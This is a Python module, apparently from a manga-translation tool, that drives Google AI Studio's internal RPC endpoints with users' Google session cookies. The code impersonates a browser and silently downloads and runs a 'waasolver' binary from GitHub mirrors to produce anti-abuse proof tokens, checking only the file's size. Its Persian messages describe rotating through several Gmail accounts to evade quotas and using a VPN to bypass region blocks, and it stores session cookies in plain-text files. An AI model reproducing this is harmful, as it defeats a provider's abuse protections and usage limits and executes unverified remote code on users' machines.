import base64
import hashlib
import json
import os
import platform
import re
import socket
import subprocess
import sys
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
import uuid

_AIS_ORIGIN = "https://aistudio.google.com"
_AIS_RPC_BASE = ("https://alkalimakersuite-pa.clients6.google.com/$rpc/"
                 "google.internal.alkali.applications.makersuite.v1."
                 "MakerSuiteService/")
_AIS_GENERATE_URL = _AIS_RPC_BASE + "GenerateContent"
_AIS_LOGGING_URL = _AIS_RPC_BASE + "GetLoggingContext"
_AIS_ACCEPT_TERMS_URL = _AIS_RPC_BASE + "AcceptTerms"
_AIS_TIER_URL = _AIS_RPC_BASE + "GetAiStudioBenefitTier"
_AIS_MODELS_URL = _AIS_RPC_BASE + "ListModels"
_AIS_DEFAULT_MODEL = "gemini-3.5-flash-lite"
_AIS_PUBLIC_KEY = "AIzaSyDdP816MREB3SkjZO04QXbjsigfcI0GWOs"
_AIS_UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:159.0) "
           "Gecko/20100101 Firefox/159.0")
_AIS_SAFETY = [[None, None, 7, 5], [None, None, 8, 5],
               [None, None, 9, 5], [None, None, 10, 5]]
_AIS_COOKIE_REQUIRED = ("SAPISID", "__Secure-1PSID")
_AIS_COOKIE_HTTPONLY = ("__Secure-1PSID", "__Secure-3PSID")

try:
    from curl_cffi import requests as _ais_cffi_req
except Exception:
    _ais_cffi_req = None

_AIS_KEY_CACHE = {"key": "", "ts": 0.0}
_AIS_KEY_LOCK = threading.Lock()
_AIS_MAX_DAEMONS = 4
_AIS_DAEMON_SEQ = 0

_WAA_ASSET_MIRRORS = (
    "https://github.com/amirwolf5122/Manga-AutoTranslate/releases/download/models/",
    "https://gh-proxy.com/https://github.com/amirwolf5122/Manga-AutoTranslate/releases/download/models/",
)
_WAA_MIN_BYTES = 2_000_000
_WAA_READY_TIMEOUT = 420.0
_WAA_BIN_RECHECK_SECONDS = 6 * 3600.0


def _ais_asset_size(url: str, timeout: float = 20.0) -> int:
    try:
        req = urllib.request.Request(
            url, method="HEAD", headers={"User-Agent": "Mozilla/5.0"})
        with urllib.request.urlopen(req, timeout=timeout) as r:
            cl = str(r.headers.get("Content-Length") or "").strip()
            return int(cl) if cl.isdigit() else 0
    except Exception:
        return 0

_AIS_DAEMONS = {}
_AIS_DAEMON_LOCK = threading.Lock()
_AIS_CLIENTS = {}
_AIS_CLIENT_LOCK = threading.Lock()


def _ais_is_android() -> bool:
    try:
        import java
        return True
    except Exception:
        return False


def _ais_bundled_binary() -> str:
    p = str(os.environ.get("MANGA_WAASOLVER_BIN", "") or "").strip()
    if p and os.path.isfile(p):
        return p
    return ""


def aistudio_supported() -> bool:
    v = str(os.environ.get("MANGA_AISTUDIO", "") or "").strip().lower()
    if v in ("0", "off", "no", "false", "disabled"):
        return False
    if v in ("1", "on", "yes", "true", "force"):
        return True
    if _ais_is_android():
        return bool(_ais_bundled_binary())
    if _ais_bundled_binary():
        return True
    try:
        if sys.maxsize <= 2 ** 32:
            return False
        system = (platform.system() or "").lower()
        machine = (platform.machine() or "").lower()
        if system == "windows":
            return machine in ("amd64", "x86_64", "x64")
        if system == "linux" or not system:
            return machine in ("x86_64", "amd64", "aarch64", "arm64")
        return False
    except Exception:
        return False


def _ais_parse_cookie_text(text: str) -> dict:
    s = str(text or "").strip()
    if not s:
        return {}
    if s.startswith("[") or s.startswith("{"):
        try:
            data = json.loads(s)
        except Exception:
            return {}
        if isinstance(data, dict):
            data = data.get("cookies") or []
        out = {}
        if isinstance(data, list):
            for item in data:
                if (isinstance(item, dict) and item.get("name")
                        and item.get("value") is not None):
                    out[str(item["name"])] = str(item["value"])
        return out
    rows = []
    for line in s.splitlines():
        t = line.strip()
        if not t or (t.startswith("#") and not t.startswith("#HttpOnly_")):
            continue
        if t.startswith("#HttpOnly_"):
            t = t[len("#HttpOnly_"):]
        fields = t.split("\t")
        if len(fields) >= 7:
            rows.append(fields)
    if rows:
        google = [f for f in rows if "google" in str(f[0]).lower()]
        out = {}
        for f in (google or rows):
            name, value = f[5].strip(), f[6].strip()
            if name:
                out[name] = value
        return out
    out = {}
    for part in s.replace("\n", ";").split(";"):
        part = part.strip()
        if not part or "=" not in part:
            continue
        name, _, value = part.partition("=")
        out[name.strip()] = value.strip()
    return out


def _ais_int(value, default=0) -> int:
    try:
        return int(value)
    except Exception:
        return default


def _ais_accounts_from_payload(value: str) -> list:
    s = str(value or "").strip()
    if not s:
        return []
    if s.startswith("base64:"):
        s = s[len("base64:"):].strip()
    texts = [s]
    if s[:1] not in ("{", "["):
        try:
            dec = base64.b64decode(s + "=" * (-len(s) % 4)).decode("utf-8", "replace")
            if dec and dec.lstrip()[:1] in ("{", "["):
                texts.append(dec)
        except Exception:
            pass
    for text in texts:
        try:
            obj = json.loads(text)
        except Exception:
            continue
        if isinstance(obj, dict) and "cookie" in obj:
            inner = str(obj.get("cookie") or "").strip()
            if inner:
                label = str(obj.get("label") or "").strip()
                return [{"label": label, "authuser": _ais_int(obj.get("authuser")),
                         "cookie": inner}]
            continue
        if not isinstance(obj, dict):
            continue
        rows = obj.get("accounts")
        if isinstance(rows, dict):
            rows = rows.get("accounts") or []
        if not isinstance(rows, list) or not rows:
            continue
        out = []
        for item in rows:
            if not isinstance(item, dict):
                continue
            cookie_text = ""
            cookies = item.get("cookies")
            if isinstance(cookies, list) and cookies:
                parts = []
                for c in cookies:
                    if (isinstance(c, dict) and c.get("name")
                            and c.get("value") is not None):
                        parts.append(f"{c['name']}={c['value']}")
                if parts:
                    cookie_text = "; ".join(parts)
            elif isinstance(cookies, str) and "=" in cookies:
                cookie_text = cookies.strip()
            elif isinstance(item.get("cookie"), str) and "=" in item.get("cookie"):
                cookie_text = str(item["cookie"]).strip()
            if not cookie_text:
                continue
            label = str(item.get("email") or item.get("label") or "").strip()
            out.append({"label": label,
                        "authuser": _ais_int(item.get("authuser")),
                        "cookie": cookie_text})
        if out:
            return out
    return []


def _ais_accounts_from_auto(raw: str) -> list:
    s = str(raw or "").strip()
    if not s:
        return []
    if s.startswith("base64:"):
        s = s[len("base64:"):].strip()
    texts = [s]
    if s[:1] not in ("{", "["):
        try:
            dec = base64.b64decode(s + "=" * (-len(s) % 4)).decode("utf-8", "replace")
            if dec and dec.lstrip()[:1] in ("{", "["):
                texts.append(dec)
        except Exception:
            pass
    for text in texts:
        try:
            obj = json.loads(text)
        except Exception:
            continue
        if not isinstance(obj, dict) or not obj.get("auto"):
            continue
        rows = obj.get("accounts")
        if isinstance(rows, dict):
            rows = rows.get("accounts") or []
        if not isinstance(rows, list):
            continue
        out = []
        for item in rows:
            if not isinstance(item, dict):
                continue
            cookie_text = ""
            cookies = item.get("cookies")
            if isinstance(cookies, list) and cookies:
                parts = []
                for c in cookies:
                    if (isinstance(c, dict) and c.get("name")
                            and c.get("value") is not None):
                        parts.append(f"{c['name']}={c['value']}")
                if parts:
                    cookie_text = "; ".join(parts)
            elif isinstance(cookies, str) and "=" in cookies:
                cookie_text = cookies.strip()
            elif isinstance(item.get("cookie"), str) and "=" in item.get("cookie"):
                cookie_text = str(item["cookie"]).strip()
            if not cookie_text:
                continue
            out.append({
                "label": str(item.get("email") or item.get("label") or "").strip(),
                "authuser": _ais_int(item.get("authuser")),
                "cookie": cookie_text,
            })
        if out:
            return out
    return []


def aistudio_normalize_cookie(value: str) -> str:
    s = str(value or "").strip()
    if not s:
        return ""
    if s.startswith("base64:"):
        s = s[len("base64:"):].strip()
    auto_accs = _ais_accounts_from_auto(s)
    if auto_accs:
        return json.dumps({"auto": True, "accounts": auto_accs},
                          ensure_ascii=False)
    accs = _ais_accounts_from_payload(s)
    if accs:
        a = accs[0]
        obj = {"authuser": a["authuser"], "cookie": a["cookie"]}
        if a.get("label"):
            obj["label"] = a["label"]
        return json.dumps(obj, ensure_ascii=False)
    direct = ("=" in s and (";" in s or s.startswith("{") or s.startswith("[")
                            or "\t" in s or "\n" in s))
    if direct:
        return s
    try:
        raw = base64.b64decode(s + "=" * (-len(s) % 4)).decode("utf-8", "replace")
    except Exception:
        raw = ""
    if raw and "=" in raw:
        return raw
    return s


def _ais_missing_help(missing) -> str:
    names = ", ".join(missing)
    if any(n in _AIS_COOKIE_HTTPONLY for n in missing):
        return ("کوکی ناقص است — این موارد پیدا نشد: " + names
                + ". کوکیهایِ لاگینِ اصلی (__Secure-1PSID و __Secure-3PSID) "
                "HttpOnly هستند و مرورگر هیچ‌وقت به نشانک/جاوااسکریپتِ "
                "صفحه نمیدهد؛ برای همین این خروجی همیشه ناقص میماند و "
                "waasolver آن را رد میکند. به‌جای نشانک: در گوشی دکمهٔ "
                "«جیمیلهایِ AI Studio» را بزن و داخلِ خودِ اپ وارد شو؛ "
                "در PC دکمهٔ «🖥 خودکار» یا «🌐 حالت مرورگر»؛ در وب "
                "افزونهٔ کوکی را نصب کن و خروجی‌اش را بچسبان.")
    return "کوکی ناقص است — این موارد پیدا نشد: " + names


def _ais_httponly_note(cookie_text: str) -> str:
    cookies = _ais_parse_cookie_text(str(cookie_text or ""))
    lacking = [n for n in _AIS_COOKIE_HTTPONLY if not cookies.get(n)]
    if not lacking:
        return ""
    return (" (هشدار: کوکیهایِ %s در متن نیست — این خروجی از نشانکِ مرورگر "
            "آمده و برایِ waasolver کافی نیست؛ با افزونهٔ کوکی یا ورودِ "
            "داخلِ خودِ اپ دوباره بگیر.)" % "، ".join(lacking))


def aistudio_cookie_status(value: str):
    auto_accs = _ais_accounts_from_auto(aistudio_normalize_cookie(value))
    if auto_accs:
        names = [a["label"] or ("حساب " + str(a["authuser"] + 1))
                 for a in auto_accs]
        bad = []
        for a in auto_accs:
            cookies = _ais_parse_cookie_text(a["cookie"])
            if [n for n in _AIS_COOKIE_REQUIRED if not cookies.get(n)]:
                bad.append(a["label"] or str(a["authuser"]))
        if bad:
            first = _ais_parse_cookie_text(auto_accs[0]["cookie"])
            miss0 = [n for n in _AIS_COOKIE_REQUIRED if not first.get(n)]
            return False, ("کوکی این حسابها ناقص است: " + "، ".join(bad)
                           + " — " + _ais_missing_help(miss0))
        if not aistudio_supported():
            return False, ("این سیستم waasolver را پشتیبانی نمی‌کند "
                           "(arm ۳۲بیتی / ۳۲بیتی / مک) — از گزینهٔ Gemini یا custom استفاده کنید.")
        return True, ("حالت auto فعال است — %d حساب: %s — در صورتِ خطا/سهمیه،"
                      " خودکار به جیمیلِ بعدی میرود.%s"
                      % (len(auto_accs), "، ".join(names[:6]),
                         _ais_httponly_note(auto_accs[0]["cookie"])))
    accs = _ais_accounts_from_payload(str(value or ""))
    if accs:
        names = []
        for a in accs:
            names.append(a["label"] or ("حساب " + str(a["authuser"] + 1)))
        cookies = _ais_parse_cookie_text(accs[0]["cookie"])
        missing = [n for n in _AIS_COOKIE_REQUIRED if not cookies.get(n)]
        if missing:
            return False, _ais_missing_help(missing)
        if not aistudio_supported():
            return False, ("این سیستم waasolver را پشتیبانی نمی‌کند "
                           "(arm ۳۲بیتی / ۳۲بیتی / مک) — از گزینهٔ Gemini یا custom استفاده کنید.")
        return True, ("کوکی معتبر است — %d حساب: %s — waasolver هنگام شروعِ ترجمه "
                      "خودکار دانلود و اجرا می‌شود.%s"
                      % (len(accs), "، ".join(names[:6]),
                         _ais_httponly_note(accs[0]["cookie"])))
    raw = aistudio_normalize_cookie(value)
    if not raw:
        return False, "کوکی AI Studio خالی است."
    cookies = _ais_parse_cookie_text(raw)
    missing = [n for n in _AIS_COOKIE_REQUIRED if not cookies.get(n)]
    if missing:
        return False, _ais_missing_help(missing)
    if not aistudio_supported():
        return False, ("این سیستم waasolver را پشتیبانی نمی‌کند "
                       "(arm ۳۲بیتی / ۳۲بیتی / مک) — از گزینهٔ Gemini یا custom استفاده کنید.")
    return True, ("کوکی معتبر است (%d مورد) — waasolver هنگام شروعِ ترجمه خودکار "
                  "دانلود و اجرا می‌شود." % len(cookies))


def _ais_cache_dir() -> str:
    base = (os.environ.get("MANGA_AISTUDIO_HOME")
            or os.path.join(os.path.expanduser("~"), ".cache", "manga_waasolver"))
    try:
        os.makedirs(base, exist_ok=True)
    except Exception:
        pass
    return base


def _ais_free_port() -> int:
    s = socket.socket()
    try:
        s.bind(("127.0.0.1", 0))
        return int(s.getsockname()[1])
    finally:
        s.close()


def _ais_binary_name() -> str:
    system = (platform.system() or "").lower()
    machine = (platform.machine() or "").lower()
    if system == "windows":
        return "waasolver-windows-amd64.exe"
    if machine in ("aarch64", "arm64"):
        return "waasolver-linux-arm64"
    return "waasolver-linux-amd64"


def _ais_download_binary(log=print) -> str:
    bundled = _ais_bundled_binary()
    if bundled:
        return bundled
    name = _ais_binary_name()
    path = os.path.join(_ais_cache_dir(), name)
    if os.path.isfile(path) and os.path.getsize(path) >= _WAA_MIN_BYTES:
        try:
            age = time.time() - os.path.getmtime(path)
        except Exception:
            age = 0.0
        if age > _WAA_BIN_RECHECK_SECONDS:
            stale = False
            for base in _WAA_ASSET_MIRRORS:
                remote = _ais_asset_size(base + name)
                if remote:
                    stale = remote != os.path.getsize(path)
                    break
            if stale:
                try:
                    os.remove(path)
                except Exception:
                    pass
                log("[aistudio] نسخهٔ waasolver ریلیس عوض شده — "
                    "نسخهٔ تازه دانلود میشود …")
            else:
                try:
                    os.utime(path, None)
                except Exception:
                    pass
        if os.path.isfile(path):
            return path
    last = None
    for base in _WAA_ASSET_MIRRORS:
        url = base + name
        try:
            log(f"[aistudio] دانلودِ waasolver ({name}) …")
            req = urllib.request.Request(
                url, headers={"User-Agent": "Mozilla/5.0"})
            with urllib.request.urlopen(req, timeout=300) as r:
                blob = r.read()
            if len(blob) < _WAA_MIN_BYTES:
                raise RuntimeError("فایل ناقص (%d بایت)" % len(blob))
            tmp = path + ".part"
            with open(tmp, "wb") as f:
                f.write(blob)
            os.replace(tmp, path)
            if os.name != "nt":
                os.chmod(path, 0o755)
            log(f"[aistudio] waasolver آماده شد "
                f"({len(blob) // 1024 // 1024} MB).")
            return path
        except Exception as e:
            last = e
    raise RuntimeError(
        f"دانلودِ waasolver ناموفق بود: {last}. "
        f"آدرس دستی: {_WAA_ASSET_MIRRORS[0] + name}")


class _AisHttpError(RuntimeError):
    def __init__(self, code: int, body: str):
        self.status = int(code)
        self.body = str(body or "")
        super().__init__(f"HTTP {self.status}: {self.body[:300]}")


class _AisDaemon:
    def __init__(self):
        self.proc = None
        self.port = 0
        self.authuser = 0
        self.acct_key = "default"
        self.cookie = ""
        self.last_used = 0.0
        self.seq = 0
        self.proof_lock = threading.Lock()
        self.log_path = os.path.join(_ais_cache_dir(), "waasolver.log")

    def _http(self, method, path, payload=None, timeout=60.0):
        url = f"http://127.0.0.1:{self.port}{path}"
        data = None
        headers = {}
        if payload is not None:
            data = json.dumps(payload, ensure_ascii=False).encode("utf-8")
            headers["Content-Type"] = "application/json"
        req = urllib.request.Request(url, data=data, headers=headers,
                                     method=method)
        try:
            with urllib.request.urlopen(req, timeout=timeout) as r:
                raw = r.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as e:
            body = ""
            try:
                body = e.read().decode("utf-8", "replace")
            except Exception:
                pass
            raise _AisHttpError(e.code, body)
        try:
            return json.loads(raw or "{}")
        except Exception:
            return {}

    def health(self):
        try:
            return self._http("GET", "/health", timeout=5.0)
        except Exception:
            return {}

    def _log_tail(self) -> str:
        try:
            with open(self.log_path, "rb") as f:
                return f.read()[-1500:].decode("utf-8", "replace")
        except Exception:
            return ""

    def alive(self) -> bool:
        return self.proc is not None and self.proc.poll() is None

    def stop(self):
        p = self.proc
        self.proc = None
        if p is not None:
            try:
                if p.poll() is None:
                    p.terminate()
                    try:
                        p.wait(timeout=3.0)
                    except Exception:
                        p.kill()
            except Exception:
                pass

    def start(self, cookie: str, authuser: int = 0, acct_key: str = "",
              log=print):
        binary = _ais_download_binary(log=log)
        self.port = _ais_free_port()
        self.authuser = _ais_int(authuser)
        safe_key = re.sub(r"[^A-Za-z0-9._-]+", "_", str(acct_key or "")).strip("_")
        if not safe_key:
            safe_key = "au%d" % self.authuser
        self.acct_key = safe_key
        self.log_path = os.path.join(_ais_cache_dir(), "waasolver_%s.log" % safe_key)
        cookie_path = os.path.join(_ais_cache_dir(), "cookies_%s.txt" % safe_key)
        with open(cookie_path, "w", encoding="utf-8") as f:
            f.write(cookie)
        data_dir = os.path.join(_ais_cache_dir(), "data_%s" % safe_key)
        try:
            os.makedirs(data_dir, exist_ok=True)
        except Exception:
            pass
        cmd = [binary, "-cookie-file", cookie_path,
               "-listen", f"127.0.0.1:{self.port}",
               "-data", data_dir, "-authuser", str(self.authuser), "-lang", "en"]
        popen_kw = {}
        if os.name == "nt":
            try:
                popen_kw["creationflags"] = subprocess.CREATE_NO_WINDOW
            except Exception:
                popen_kw = {}
        else:
            env = os.environ.copy()
            if not env.get("SSL_CERT_FILE") or not os.path.isfile(env.get("SSL_CERT_FILE", "")):
                try:
                    import certifi
                    ca = certifi.where()
                    if ca and os.path.isfile(ca):
                        env["SSL_CERT_FILE"] = ca
                except Exception:
                    pass
            if not env.get("SSL_CERT_DIR"):
                ca_dirs = [d for d in (
                    "/apex/com.android.conscrypt/cacerts",
                    "/system/etc/security/cacerts",
                ) if os.path.isdir(d)]
                if ca_dirs:
                    env["SSL_CERT_DIR"] = ":".join(ca_dirs)
            popen_kw["env"] = env
        log("[aistudio] راه‌اندازیِ waasolver — ساختِ VM (تا ~۱ دقیقه) …")
        with open(self.log_path, "wb") as lf:
            self.proc = subprocess.Popen(
                cmd, stdout=lf, stderr=lf, **popen_kw)
        self.cookie = cookie
        self.last_used = time.time()
        deadline = time.time() + _WAA_READY_TIMEOUT
        while time.time() < deadline:
            if self.proc.poll() is not None:
                tail = self._log_tail()
                tlow = tail.lower()
                if ("session expired" in tlow or "servicelogin" in tlow
                        or "accounts.google.com" in tlow
                        or "missing sign-in" in tlow):
                    err = RuntimeError(
                        "کوکی AI Studio باطل شده — در مرورگر دوباره وارد شو و کوکی تازه بگیر.")
                    err.ais_kind = "auth"
                    raise err
                if "verify-account" in tlow or "must be verified" in tlow:
                    err = RuntimeError(
                        "این جیمیل نیاز به تأیید هویت گوگل دارد — در مرورگر وارد "
                        "https://aistudio.google.com/verify-account شو و تأییدش کن.")
                    err.ais_kind = "verify"
                    raise err
                if "region" in tlow and "not supported" in tlow:
                    err = RuntimeError(
                        "IP شما در منطقهٔ پشتیبانی‌نشدهٔ AI Studio است — با VPN/پروکسی اجرا کن.")
                    err.ais_kind = "region"
                    raise err
                raise RuntimeError("waasolver بسته شد: " + tail)
            h = self.health()
            if h.get("ok") and h.get("ready"):
                log("[aistudio] VM آماده است — ترجمه شروع می‌شود.")
                return
            time.sleep(0.5)
        raise RuntimeError(
            "waasolver در زمانِ معقول آماده نشد: " + self._log_tail())

    def swap_cookie(self, cookie: str, log=print):
        if cookie == self.cookie:
            self.last_used = time.time()
            return
        log("[aistudio] کوکی جدید → تعویضِ زندهٔ VM (تا ~۱ دقیقه) …")
        with self.proof_lock:
            self._http("POST", "/cookie", {"cookie": cookie}, timeout=420.0)
            self.cookie = cookie
            self.last_used = time.time()

    def proof(self, body, timeout=300.0):
        with self.proof_lock:
            self.last_used = time.time()
            r = self._http("POST", "/proof", {"body": body}, timeout=timeout)
        if isinstance(r, dict) and r.get("error"):
            raise RuntimeError(f"خطای waasolver: {str(r['error'])[:300]}")
        proof = str((r or {}).get("proof") or "")
        if not proof.startswith("!"):
            raise RuntimeError("waasolver پاسخِ proof معتبر نداد.")
        return proof


def _ais_account_slot_key(authuser: int, label: str, cookies: dict) -> str:
    au = _ais_int(authuser)
    lab = str(label or "").strip().lower()
    m = re.search(r"[a-z0-9._%+\-]+@[a-z0-9.\-]+\.[a-z]{2,}", lab)
    if m:
        ident = "em:" + m.group(0)
    else:
        ident = "sid:" + str((cookies or {}).get("SAPISID") or "")
    h = hashlib.sha256(f"{au}|{ident}".encode("utf-8", "ignore")).hexdigest()[:12]
    return f"u{au}_{h}"


def _ais_ensure_daemon(cookie: str, authuser: int = 0, acct_key: str = "",
                       log=print) -> _AisDaemon:
    global _AIS_DAEMON_SEQ
    authuser = _ais_int(authuser)
    dkey = (authuser, str(acct_key or ("au%d" % authuser)))
    with _AIS_DAEMON_LOCK:
        for k in [k0 for k0, v0 in list(_AIS_DAEMONS.items()) if not v0.alive()]:
            _AIS_DAEMONS.pop(k, None)
        d = _AIS_DAEMONS.get(dkey)
        if d is None or not d.alive():
            while len(_AIS_DAEMONS) >= _AIS_MAX_DAEMONS:
                vic_k = min(_AIS_DAEMONS.keys(),
                            key=lambda k0: (_AIS_DAEMONS[k0].last_used,
                                            _AIS_DAEMONS[k0].seq))
                vic = _AIS_DAEMONS.pop(vic_k, None)
                if vic is not None:
                    vic.stop()
            d = _AisDaemon()
            _AIS_DAEMON_SEQ += 1
            d.seq = _AIS_DAEMON_SEQ
            d.start(cookie, authuser=authuser, acct_key=dkey[1], log=log)
            _AIS_DAEMONS[dkey] = d
        else:
            _AIS_DAEMON_SEQ += 1
            d.seq = _AIS_DAEMON_SEQ
            d.swap_cookie(cookie, log=log)
        return d


def _ais_varint(value: int) -> bytes:
    out = b""
    while True:
        bits = value & 0x7F
        value >>= 7
        out += bytes([bits | (0x80 if value else 0)])
        if not value:
            return out


def _ais_encode_fields(fields) -> bytes:
    out = b""
    for index, field in enumerate(fields or []):
        number = index + 1
        if field is None:
            continue
        if isinstance(field, str):
            payload = field.encode("utf-8")
            out += _ais_varint(number << 3 | 2) + _ais_varint(len(payload)) + payload
        elif isinstance(field, bool):
            out += _ais_varint(number << 3) + _ais_varint(1 if field else 0)
        elif isinstance(field, int):
            out += _ais_varint(number << 3) + _ais_varint(field)
    return out


class _AisStreamFrames:

    def __init__(self):
        self._buf = ""
        self._pos = 0
        self._depth = 0
        self._in_str = False
        self._esc = False
        self._doc_child_seen = False
        self._frames_open = False
        self._frame_start = -1

    def feed(self, chunk: bytes) -> list:
        try:
            self._buf += chunk.decode("utf-8", "replace")
        except Exception:
            self._buf += str(chunk)
        out = []
        i = self._pos
        n = len(self._buf)
        while i < n:
            c = self._buf[i]
            if self._in_str:
                if self._esc:
                    self._esc = False
                elif c == "\\":
                    self._esc = True
                elif c == '"':
                    self._in_str = False
                i += 1
                continue
            if c == '"':
                self._in_str = True
            elif c == "[":
                if self._depth == 0:
                    self._doc_child_seen = False
                    self._frames_open = False
                elif self._depth == 1 and not self._doc_child_seen:
                    self._doc_child_seen = True
                    self._frames_open = True
                elif self._depth == 2 and self._frames_open:
                    self._frame_start = i
                self._depth += 1
            elif c == "]":
                self._depth -= 1
                if self._depth == 2 and self._frame_start >= 0 \
                        and self._frames_open:
                    frame_text = self._buf[self._frame_start:i + 1]
                    self._frame_start = -1
                    frame = None
                    try:
                        frame = json.loads(frame_text)
                    except Exception:
                        frame = None
                    if frame is not None:
                        out.append(frame)
                elif self._depth == 1:
                    self._frames_open = False
                elif self._depth == 0:
                    self._doc_child_seen = False
                    self._frames_open = False
            i += 1
        self._pos = i
        if self._pos > 262144 and self._frame_start < 0:
            self._buf = ""
            self._pos = 0
        return out


_AIS_MODEL_BAN = (
    "computer-use", "computer_use", "antigravity", "veo", "lyria",
    "image", "tts", "audio", "embedding", "robotics", "omni",
    "imagen", "nano-banana", "chirp", "aqa", "dream", "transcribe",
    "decision", "dialog", "gecko", "vision", "native-audio",
    "bidirectional", "workspace", "guard", "shield", "music",
    "live", "sora", "video", "screen", "3d", "genie-", "deep-research",
)

_AIS_ROTATING_COOKIES = (
    "SIDCC", "__Secure-1PSIDCC", "__Secure-3PSIDCC",
    "__Secure-1PSIDTS", "__Secure-3PSIDTS",
    "__Secure-1PSIDRTS", "__Secure-3PSIDRTS",
    "NID", "AEC", "__Secure-ENID",
)


def _ais_model_ok(name: str, methods) -> bool:
    low = str(name or "").lower()
    if not low:
        return False
    if any(b in low for b in _AIS_MODEL_BAN):
        return False
    if methods is not None:
        ok = any("generatecontent" in str(m or "").lower()
                 for m in methods)
        if not ok:
            return False
    return True


def _ais_row_meta(row) -> dict:
    meta = {
        "max_out": 65536,
        "has18": True,
        "has64": True,
        "has52": False,
        "has35": False,
        "think_lvl": None,
        "think_levels": [],
        "paid": False,
        "access": [],
        "is_inter": False,
    }
    if not isinstance(row, list):
        return meta
    try:
        if len(row) > 6 and isinstance(row[6], int) and row[6] > 0:
            meta["max_out"] = int(row[6])
    except Exception:
        pass
    caps = set()
    try:
        if len(row) > 64 and isinstance(row[64], list):
            caps = {int(x) for x in row[64] if isinstance(x, int)}
            meta["has18"] = 18 in caps
            meta["has64"] = 64 in caps
            meta["has52"] = 52 in caps
            meta["has35"] = 35 in caps
    except Exception:
        pass
    try:
        if len(row) > 77 and row[77] == 2:
            meta["paid"] = True
    except Exception:
        pass
    try:
        if len(row) > 82 and isinstance(row[82], list):
            meta["access"] = [int(x) for x in row[82] if isinstance(x, int)]
    except Exception:
        pass
    try:
        inter = row[78] if len(row) > 78 else None
        if isinstance(inter, list) and len(inter) > 3 and inter[3] in (1, 2):
            meta["is_inter"] = True
    except Exception:
        pass
    try:
        th = row[71] if len(row) > 71 else None
        if isinstance(th, list):
            if len(th) > 5 and isinstance(th[5], int):
                meta["think_lvl"] = int(th[5])
            if len(th) > 6 and isinstance(th[6], list):
                meta["think_levels"] = [int(x) for x in th[6] if isinstance(x, int)]
    except Exception:
        pass
    return meta


def _ais_tier_allows(meta: dict, tier: int) -> bool:
    if meta.get("is_inter"):
        return False
    access = meta.get("access") or []
    t = _ais_int(tier, 0)
    if t in (0, 3):
        if meta.get("paid"):
            return False
        if access and all(a in (1, 3, 4) for a in access):
            return False
    elif t == 1:
        if access and all(a in (1, 4) for a in access):
            return False
    return True


def _ais_model_sort_key(name):
    n = str(name or "").lower().replace("models/", "")
    if n.startswith("gemma"):
        return (1, 0.0, 5, n)
    m = re.search(r"gemini-(\d+(?:\.\d+)*)", n)
    ver = 0.0
    try:
        if m:
            ver = float(m.group(1))
    except Exception:
        ver = 0.0
    is_flash = "flash" in n
    is_lite = "lite" in n
    is_pro = "pro" in n and not is_flash
    if is_flash:
        rank = 0
    elif is_lite:
        rank = 1
    elif is_pro:
        rank = 2
    else:
        rank = 3
    return (0, -ver, rank, n)


def _ais_filter_models(rows, tier: int = 0):
    out = []
    fallback = []
    for row in rows:
        if isinstance(row, list) and row and isinstance(row[0], str):
            name = row[0].replace("models/", "")
            methods = row[7] if (len(row) > 7 and isinstance(row[7], list)) else None
            if _ais_model_ok(name, methods):
                meta = _ais_row_meta(row)
                fallback.append(name)
                if _ais_tier_allows(meta, tier):
                    out.append(name)
    out = sorted(set(out), key=_ais_model_sort_key)
    if out:
        return out
    fallback = sorted(set(fallback), key=_ais_model_sort_key)
    if fallback:
        return fallback
    for row in rows:
        if isinstance(row, list) and row and isinstance(row[0], str):
            out.append(row[0].replace("models/", ""))
    return sorted(set(out), key=_ais_model_sort_key)


def _ais_extract_email(label: str) -> str:
    m = re.search(r"[a-zA-Z0-9._%+\-]+@[a-zA-Z0-9.\-]+\.[a-zA-Z]{2,}",
                  str(label or ""))
    return m.group(0).lower() if m else ""


def _ais_src_hash(cookies: dict) -> str:
    parts = [str((cookies or {}).get(k) or "")
             for k in ("SAPISID", "__Secure-1PSID", "__Secure-3PSID")]
    return hashlib.sha256("|".join(parts).encode("utf-8", "ignore")).hexdigest()[:20]


def _ais_fetch_public_key() -> str:
    now = time.time()
    with _AIS_KEY_LOCK:
        if _AIS_KEY_CACHE["key"] and now - _AIS_KEY_CACHE["ts"] < 6 * 3600:
            return _AIS_KEY_CACHE["key"]
    key = ""
    try:
        if _ais_cffi_req is not None:
            r = _ais_cffi_req.get(
                _AIS_ORIGIN + "/",
                headers={"User-Agent": _AIS_UA, "Accept": "text/html"},
                impersonate="firefox",
                timeout=15.0,
            )
            html = r.text if getattr(r, "status_code", 0) == 200 else ""
        else:
            req = urllib.request.Request(
                _AIS_ORIGIN + "/",
                headers={"User-Agent": _AIS_UA, "Accept": "text/html"},
            )
            with urllib.request.urlopen(req, timeout=15.0) as r:
                html = r.read().decode("utf-8", "replace")
        m = re.search(r'"WIu0Nc":"([^"]+)"', html or "")
        if m and m.group(1):
            key = m.group(1).strip()
    except Exception:
        key = ""
    if key:
        with _AIS_KEY_LOCK:
            _AIS_KEY_CACHE["key"] = key
            _AIS_KEY_CACHE["ts"] = now
        return key
    return _AIS_PUBLIC_KEY


class _AisRawResp:
    def __init__(self, status: int, headers, body_bytes: bytes = b"", stream_iter=None, close_fn=None):
        self.status = int(status)
        self.headers = headers
        self._body = body_bytes
        self._pos = 0
        self._iter = stream_iter
        self._close_fn = close_fn

    def read(self, n: int = -1) -> bytes:
        if self._iter is None:
            if n is None or n < 0:
                out = self._body[self._pos:]
                self._pos = len(self._body)
                return out
            out = self._body[self._pos:self._pos + n]
            self._pos += len(out)
            return out
        try:
            chunk = next(self._iter)
            return chunk if isinstance(chunk, (bytes, bytearray)) else bytes(chunk)
        except StopIteration:
            return b""

    def close(self):
        if self._close_fn is not None:
            try:
                self._close_fn()
            except Exception:
                pass


class AIStudioClient:
    def __init__(self, cookie_text: str, log=print):
        authuser = 0
        label = ""
        raw = aistudio_normalize_cookie(cookie_text)
        try:
            obj = json.loads(raw)
        except Exception:
            obj = None
        if isinstance(obj, dict) and "cookie" in obj:
            authuser = _ais_int(obj.get("authuser"))
            label = str(obj.get("label") or obj.get("email") or "").strip()
            raw = str(obj.get("cookie") or "").strip()
        cookies = _ais_parse_cookie_text(raw)
        missing = [n for n in _AIS_COOKIE_REQUIRED if not cookies.get(n)]
        if missing:
            raise RuntimeError(
                "کوکی AI Studio ناقص است — این موارد پیدا نشد: "
                + ", ".join(missing))
        self._lock = threading.Lock()
        self._authuser = authuser
        self._label = label
